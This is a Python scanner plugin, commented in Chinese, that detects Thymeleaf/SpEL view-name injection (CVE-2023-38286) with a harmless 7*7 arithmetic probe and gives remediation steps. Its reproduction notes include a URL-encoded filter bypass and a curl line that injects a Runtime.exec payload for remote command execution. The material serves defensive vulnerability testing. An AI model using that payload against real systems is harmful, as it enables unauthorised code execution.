"""Thymeleaf/SpEL 视图名注入检测——__${7*7}__::.x 算术探针，按求值结果 49 保守判定（CVE-2023-38286）。"""
# Thymeleaf/SpEL 模板注入：路径注入 __${7*7}__::.x 探针，按响应是否含 49 判定（保守判定）

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult
from core.http import join_url
from lib.colors import no, ok
from lib.output import emit
from lib.reachability import login_wall_evidence, login_wall_reason
from plugins.base import PluginBase


class ThymeleafSstiPlugin(PluginBase):
    name = "Thymeleaf/SpEL 模板注入"
    cve = "CVE-2023-38286"
    cve_published = "2023-07-14"
    source = "NVD"
    severity = "high"
    category = "vuln"
    description = (
        "Thymeleaf 视图名注入：当 URL 路径被作为视图名传给 Thymeleaf 解析时，"
        "__${7*7}__::.x 会被求值为 49。本插件仅用算术表达式探针验证，不执行命令"
    )
    fix = (
        "禁止将用户可控路径直接作为视图名；使用 @Controller + @ResponseBody 显式标注；"
        "升级 Spring/Thymeleaf 修复 CVE-2023-38286 等已知漏洞；URL 白名单路由"
    )
    fix_detail = (
        "【升级方案】升级 Thymeleaf 至 3.1.2.RELEASE+（修复 CVE-2023-38286）\n"
        "  pom.xml: <thymeleaf.version>3.1.2.RELEASE</thymeleaf.version>\n"
        "【代码修复】所有 Controller 方法用 @ResponseBody 或 @RestController 显式标注，避免返回视图名：\n"
        "  @RestController  // 整个类都返回 JSON，不走视图解析\n"
        "  public class ApiController { ... }\n"
        "【代码修复】禁止 Controller 返回用户可控路径：\n"
        '  - 错误：return "redirect:" + userInput;\n'
        '  - 正确：return "redirect:/fixed/path";\n'
        "【配置加固】Spring Security 添加 URL 白名单：\n"
        "  .anyRequest().authenticated()  // 默认拒绝未匹配请求\n"
        "【WAF 规则】拦截 URL 路径含 __${ 或 __*{ 的请求（Thymeleaf 表达式特征）\n"
        "【合规】OWASP A03:2021 注入；等保 2.0 8.1.3 输入校验"
    )
    reproduce = (
        "# 1. 探针：发送 __${7*7}__::.x 作为路径，检查响应是否含 49：\n"
        'curl -i "http://target/__${7*7}__::.x"\n'
        "\n"
        "# 2. 使用 URL 编码绕过部分过滤：\n"
        'curl -i "http://target/__%24%7B7*7%7D__::.x"\n'
        "\n"
        '# 预期响应：HTTP 500/404 错误页面或响应体含 "49" 字样（表达式已求值）\n'
        "\n"
        "# 3. 进阶利用（仅授权测试，执行 id 命令）：\n"
        "curl -i \"http://target/__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x\"\n"
        "  # 响应会执行 id 命令，需结合响应时间或 OOB 验证"
    )
    # D2：Thymeleaf SSTI 全版本存在（取决于 Controller 是否返回用户可控视图名）
    affected_versions = ""  # 模板注入风险各版本均需验证，全版本适用
    # D12：CVSS v3.1 + 合规映射
    cvss_vector = "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"
    compliance = "等保2.0:8.1.3;OWASP:A03:2021"
    # D7: WAF 绕过支持
    vuln_type = "rce"
    supports_waf_bypass = True

    # 探针：__${7*7}__::.x 求值后 Thymeleaf 视图名变为 49（路径未配置时报错页含 49）
    # 不使用 Runtime.exec 类破坏性 payload（agents.md §7）
    PROBE = "__${7*7}__::.x"
    # 求值结果（用于判定命中）
    EVAL_RESULT = "49"
    # 原始表达式片段（用于排除「原文反射」误报）
    RAW_REFLECTION = "7*7"

    # 模板引擎求值失败的强特征关键字。
    # 加固说明：原列表含 "template"/"expression"/"viewName" 等泛用词，任何带 <template>
    # 标签或前端模板字符串的正常页面都会命中，与「49」叠加后造成误报。
    # 现仅保留只会在 Thymeleaf/SpEL 真实求值链路中出现的强特征。
    ENGINE_EVIDENCE_KEYWORDS = [
        "org.thymeleaf",
        "TemplateProcessingException",
        "TemplateInputException",
        "SpelEvaluationException",
        "SpelParseException",
        "EL104",
        "Cannot resolve",  # Spring 视图名解析失败（SSTI 的典型伴随症状）
    ]

    # 候选探测路径：RuoYi 不同版本的可疑端点（保守起见探测多个，任一命中即判存在）
    CANDIDATE_PATHS = [
        PROBE,  # 根路径注入
        f"getInfo/{PROBE}",  # 用户信息接口路径片段注入
        f"system/user/{PROBE}",  # 用户管理路径
        f"demo/table/{PROBE}",  # 示例页面
    ]

    def verify(self, target, session):
        """用 __${7*7}__::.x 算术探针逐候选路径探测 Thymeleaf/SpEL 视图名注入（仅验证，不执行命令）。

        @param target: 目标站点根 URL
        @param session: 共享 HTTP 会话（SessionManager 管理连接复用）
        @return: ScanResult — 求值结果 49 + 引擎关键字双重命中则 CONFIRMED；仅 49 则 UNKNOWN 待复核；无求值迹象则 SAFE；全部网络异常则 UNKNOWN
        """
        # 候选路径任一强命中即判存在；弱命中（含 49 无引擎特征）全部扫完后上报 UNKNOWN；
        # 全部无 49 判 SAFE；全部网络异常判 UNKNOWN
        got_response = False
        weak_hit = None  # (path, url, text)：记住弱命中候选
        wall_reasons = []  # 登录墙原因：候选路径被 302/登录页拦截时，SAFE 不成立
        for path in self.CANDIDATE_PATHS:
            # Tomcat/Spring 默认会剥离 URL 路径中的裸花括号 {}，导致 __${7*7}__ 退化成
            # __$7*7__ 而失去求值能力。对探针中的特殊字符做百分号编码，使其在路径中存活，
            # 服务端解码后得到原始 __${7*7}__ 再被 SpEL 求值（与真实 SSTI 探测一致）。
            enc = path.replace("$", "%24").replace("{", "%7B").replace("}", "%7D")
            url = join_url(target, enc)
            try:
                resp = session.get(url)
            except Exception:
                # 网络异常不阻断，继续尝试下一个候选路径
                continue
            got_response = True
            _wall = login_wall_reason(resp)
            if _wall:
                wall_reasons.append(_wall)
                continue
            text = resp.text or ""
            # 判定：响应含求值结果 49 且含模板引擎强特征即命中。
            # 原文反射（7*7）不再否决强命中：错误页会同时回显原始探针路径与求值后的视图名，
            # 若因此排除，真实命中会被静默丢弃（假阴性）
            if self.EVAL_RESULT in text:
                lower_text = text.lower()
                has_engine_evidence = any(kw.lower() in lower_text for kw in self.ENGINE_EVIDENCE_KEYWORDS)
                # 严格判定：49 + 引擎强特征同时出现才算命中
                if has_engine_evidence:
                    emit(ok("存在 Thymeleaf/SpEL 模板注入漏洞"))
                    return ScanResult(
                        kind="vuln",
                        name=self.name,
                        severity=self.severity,
                        status=STATUS_CONFIRMED,
                        url=url,
                        evidence=f"响应含求值结果 {self.EVAL_RESULT} 且含模板引擎特征，前 200 字节：{text[:200]}",
                        extra={"probe": path, "eval_result": self.EVAL_RESULT},
                        fix=self.fix,
                    )
                # 49 但无引擎强特征：可能只是业务数值巧合；若响应仅回显原始探针
                # （含 7*7 原文且未求值），按噪声处理，否则记录弱命中后继续扫其余候选路径。
                # 历史缺陷：此处原为直接 return UNKNOWN，会在第一个「碰巧含 49」的路径上
                # 提前终止循环，漏掉后面真正命中的候选路径。
                if weak_hit is None and self.RAW_REFLECTION not in text:
                    weak_hit = (path, url, text)

        # 全部候选路径扫完，存在弱命中且无强命中 → UNKNOWN 待人工复核（不判 SAFE 避免漏报）
        if weak_hit is not None:
            path, url, text = weak_hit
            emit(no(f"Thymeleaf SSTI：候选 {path} 响应含 {self.EVAL_RESULT} 但无引擎特征，待复核"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url,
                evidence=f"响应含 {self.EVAL_RESULT} 但无模板引擎强特征，需人工复核，前 200 字节：{text[:200]}",
                extra={"probe": path},
            )

        # 有候选路径被登录墙拦截：至少有一部分没测到，SAFE 不成立
        if wall_reasons:
            emit(no("Thymeleaf SSTI：候选路径被登录墙拦截，无法判定"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=join_url(target, self.CANDIDATE_PATHS[0]),
                evidence=login_wall_evidence(wall_reasons[0], "模板注入是否存在"),
            )

        # 所有候选路径均无 49 出现 → 判 SAFE（无求值迹象）
        if got_response:
            emit(no("不存在 Thymeleaf/SpEL 模板注入漏洞"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_SAFE,
                url=join_url(target, self.CANDIDATE_PATHS[0]),
                evidence=f"所有候选路径均无求值结果 {self.EVAL_RESULT}",
            )
        emit(no("Thymeleaf SSTI：所有候选路径网络异常，无法判定"))
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=join_url(target, self.CANDIDATE_PATHS[0]),
            evidence="所有候选路径均网络异常",
        )
